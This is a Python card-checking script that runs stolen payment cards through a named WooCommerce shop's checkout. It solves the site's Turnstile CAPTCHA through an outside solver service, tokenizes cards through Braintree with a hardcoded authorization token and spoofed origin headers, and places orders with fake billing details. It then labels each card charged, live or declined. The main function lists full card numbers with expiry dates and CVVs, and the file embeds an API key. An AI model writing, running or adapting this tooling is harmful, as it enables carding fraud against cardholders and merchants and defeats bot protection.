import asyncio
import json
import random
import re
import time
import sys
from curl_cffi.requests import AsyncSession
import requests as sync_requests

sys.stdout.reconfigure(line_buffering=True)

# ═══════════════════ Solver ═══════════════════
SOLVER_API = "http://157.173.28.22:8000"
SOLVER_KEY = "abokarma_ql0ypcmn1m9mq6z50auzyi3b"
SOLVER_HEADERS = {"x-api-key": SOLVER_KEY, "Content-Type": "application/json"}

# ═══════════════════ Target ═══════════════════
SITE_URL = "https://phyliciamasonheimer.com"
CHECKOUT_URL = f"{SITE_URL}/checkout/"
WC_AJAX_URL = f"{SITE_URL}/?wc-ajax=checkout"
CART_URL = f"{SITE_URL}/cart/"
PRODUCT_ID = "173508"  # Virtue Sticker

BRAINTREE_AUTH_FP = "eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3OTc1MzM2OTQsImp0aSI6IjRlOWYxMjM4LWM3N2MtNDYwZi05NzdhLTVmNDg4ZmRjZmJhYSIsInN1YiI6ImQ2dzVqNTM0d2J0emNrcHciLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6ImQ2dzVqNTM0d2J0emNrcHciLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbInRva2VuaXplX2FuZHJvaWRfcGF5Il0sIm9wdGlvbnMiOnt9fQ.PUYGuFK0eGvJKLxP7bnWA3GXrYvKH5ybyLwtX7rB66l6O3UlCP0DzPFiL5S8rw-4OjTX7oFTPHLcRNIITJ-8Lg"


def solve_turnstile(url, sitekey, timeout=180):
    print(f"[*] Solving Turnstile...", flush=True)
    try:
        r = sync_requests.post(f"{SOLVER_API}/v2", headers=SOLVER_HEADERS,
                               json={"url": url, "sitekey": sitekey}, timeout=30)
        if r.status_code != 200:
            print(f"[!] Solver error: {r.status_code} - {r.text[:200]}", flush=True)
            return None
        task_id = r.json().get("task_id")
        if not task_id:
            print(f"[!] No task_id", flush=True)
            return None
        print(f"[+] Task ID: {task_id}", flush=True)
        start = time.time()
        while time.time() - start < timeout:
            rr = sync_requests.get(f"{SOLVER_API}/result/{task_id}", headers=SOLVER_HEADERS, timeout=20)
            if rr.status_code == 202:
                time.sleep(1.5)
                continue
            try:
                data = rr.json()
            except:
                return None
            token = data.get("token")
            if token:
                print(f"[+] Token: {token[:60]}...", flush=True)
                return token
            print(f"[!] No token: {data}", flush=True)
            return None
    except Exception as e:
        print(f"[!] Solver exception: {e}", flush=True)
        return None
    return None


async def check_phylicia(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}

    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2:
        yy = "20" + yy

    # curl_cffi impersonate = Chrome 124
    async with AsyncSession(impersonate="chrome124") as session:
        try:
            # 1. جيب الصفحة الرئيسية
            print("[*] Loading homepage...", flush=True)
            await session.get(SITE_URL, headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
            }, timeout=30)

            # 2. ضيف المنتج للسلة
            print(f"[*] Adding product {PRODUCT_ID} to cart...", flush=True)
            add_url = f"{SITE_URL}/?add-to-cart={PRODUCT_ID}"
            add_r = await session.get(add_url, headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Referer": SITE_URL,
            }, timeout=30, allow_redirects=True)
            print(f"[+] Add-to-cart: {add_r.status_code}, URL: {add_r.url}", flush=True)

            # 3. تحقق من السلة
            cart_r = await session.get(CART_URL, timeout=30)
            cart_has_items = "woocommerce-cart-form" in cart_r.text and ("Virtue Sticker" in cart_r.text or "cart_item" in cart_r.text)
            print(f"[+] Cart: {cart_r.status_code}, has items: {cart_has_items}", flush=True)

            if not cart_has_items:
                return {"status": "ERROR", "message": "Product not added to cart"}

            # 4. اذهب إلى الـ checkout
            print("[*] Loading checkout...", flush=True)
            r = await session.get(CHECKOUT_URL, headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.9",
                "Referer": CART_URL,
            }, timeout=30)

            print(f"[+] Checkout: {r.status_code}, URL: {r.url}", flush=True)

            if "/cart" in r.url and "/checkout" not in r.url:
                return {"status": "ERROR", "message": "Still redirected to cart"}

            html = r.text
            print(f"[+] HTML size: {len(html)} chars", flush=True)

            # 5. استخرج WC nonce
            wc_nonce = None
            for pat in [
                r'id=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)["\']',
                r'name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)["\']',
                r'"woocommerce-process-checkout-nonce"\s*:\s*"([^"]+)"',
            ]:
                m = re.search(pat, html)
                if m:
                    wc_nonce = m.group(1)
                    break

            if not wc_nonce:
                return {"status": "ERROR", "message": "WC nonce not found"}

            print(f"[+] WC Nonce: {wc_nonce}", flush=True)

            # 6. Site key
            site_key = None
            for pat in [
                r'id=["\']cf-turnstile-woo-checkout["\'][^>]*data-sitekey=["\']([^"\']+)["\']',
                r'data-sitekey=["\']([^"\']+)["\']',
                r'"sitekey"\s*:\s*"([^"]+)"',
            ]:
                m = re.search(pat, html, re.IGNORECASE)
                if m:
                    site_key = m.group(1)
                    break

            if not site_key:
                return {"status": "ERROR", "message": "Site key not found"}

            print(f"[+] Site Key: {site_key}", flush=True)

            # 7. حل الـ Turnstile
            token = await asyncio.get_event_loop().run_in_executor(
                None, solve_turnstile, CHECKOUT_URL, site_key
            )
            if not token:
                return {"status": "ERROR", "message": "Turnstile failed"}

            # 8. Braintree tokenize
            print("[*] Tokenizing card...", flush=True)
            bt_url = "https://payments.braintree-api.com/graphql"
            bt_query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
            }"""
            bt_vars = {"input": {"creditCard": {
                "number": cc, "expirationMonth": mm, "expirationYear": yy, "cvv": cvv
            }, "options": {"validate": False}}}
            bt_body = {
                "clientSdkMetadata": {"source": "client", "integration": "custom",
                                      "sessionId": str(random.randint(100000, 999999))},
                "query": bt_query, "variables": bt_vars, "operationName": "TokenizeCreditCard"
            }

            btr = await session.post(bt_url, json=bt_body, headers={
                "Authorization": f"Bearer {BRAINTREE_AUTH_FP}",
                "Content-Type": "application/json",
                "Origin": "https://js.stripe.com",
                "Referer": "https://js.stripe.com/",
            }, timeout=30)

            print(f"[+] Braintree: {btr.status_code}", flush=True)
            if btr.status_code != 200:
                return {"status": "DECLINED", "message": f"Braintree {btr.status_code}: {btr.text[:150]}"}

            bt_json = btr.json()
            bt_token = bt_json.get("data", {}).get("tokenizeCreditCard", {}).get("token")
            if not bt_token:
                return {"status": "DECLINED", "message": f"Braintree token missing: {btr.text[:200]}"}

            print(f"[+] Braintree: {bt_token[:30]}...", flush=True)

            # 9. ابعت الـ Checkout
            data = {
                "billing_email": f"wafa{random.randint(1000, 9999)}@gmail.com",
                "ship_to_different_address": "1",
                "shipping_first_name": "Wafa", "shipping_last_name": "Bro",
                "shipping_address_1": "W24", "shipping_address_2": "",
                "shipping_city": "Carifnia", "shipping_state": "MA",
                "shipping_country": "US", "shipping_postcode": "80011",
                "shipping_method[0]": "flat_rate:19",
                "fc_previous_selected_shipping_method[0]": "flat_rate:19",
                "order_comments": "",
                "billing_same_as_shipping": "1",
                "billing_same_as_shipping_previous": "1",
                "billing_same_as_shipping_available": "1",
                "billing_first_name": "Wafa", "billing_last_name": "Bro",
                "billing_address_1": "W24", "billing_address_2": "",
                "billing_city": "Carifnia", "billing_state": "MA",
                "billing_country": "US", "billing_postcode": "80011",
                "tax_id": "", "coupon_code": "",
                "payment_method": "braintree_cc",
                "braintree_cc_nonce_key": bt_token,
                "braintree_cc_device_data": json.dumps({"correlation_id": str(random.randint(100000, 999999))}),
                "braintree_cc_3ds_nonce_key": "",
                "braintree_paypal_nonce_key": "",
                "braintree_venmo_nonce_key": "",
                "braintree_applepay_nonce_key": "",
                "cf-turnstile-response": token,
                "woocommerce-process-checkout-nonce": wc_nonce,
                "_wp_http_referer": "/?wc-ajax=update_order_review",
            }

            print("[*] Sending checkout...", flush=True)
            cr = await session.post(WC_AJAX_URL, data=data, headers={
                "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                "X-Requested-With": "XMLHttpRequest",
                "Origin": SITE_URL, "Referer": CHECKOUT_URL,
                "Accept": "application/json, text/javascript, */*; q=0.01",
            }, timeout=30)

            print(f"[+] Checkout {cr.status_code}: {cr.text[:400]}", flush=True)

            try:
                j = cr.json()
                if j.get("result") == "success":
                    return {"status": "CHARGED", "message": "Order placed!"}
                if j.get("result") == "failure":
                    msgs = j.get("messages", "")
                    if "insufficient" in msgs.lower():
                        return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS"}
                    m = re.search(r'<li>(.*?)</li>', msgs, re.DOTALL)
                    return {"status": "DECLINED", "message": m.group(1).strip() if m else msgs[:200]}
                return {"status": "DECLINED", "message": cr.text[:200]}
            except:
                return {"status": "DECLINED", "message": cr.text[:200]}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}


async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689",
    ]
    for card in cards:
        print(f"\n{'=' * 60}", flush=True)
        print(f"[*] Checking: {card}", flush=True)
        print(f"{'=' * 60}", flush=True)
        result = await check_phylicia(card)
        print(f"\n[+] FINAL: {result}", flush=True)


if __name__ == "__main__":
    asyncio.run(main())
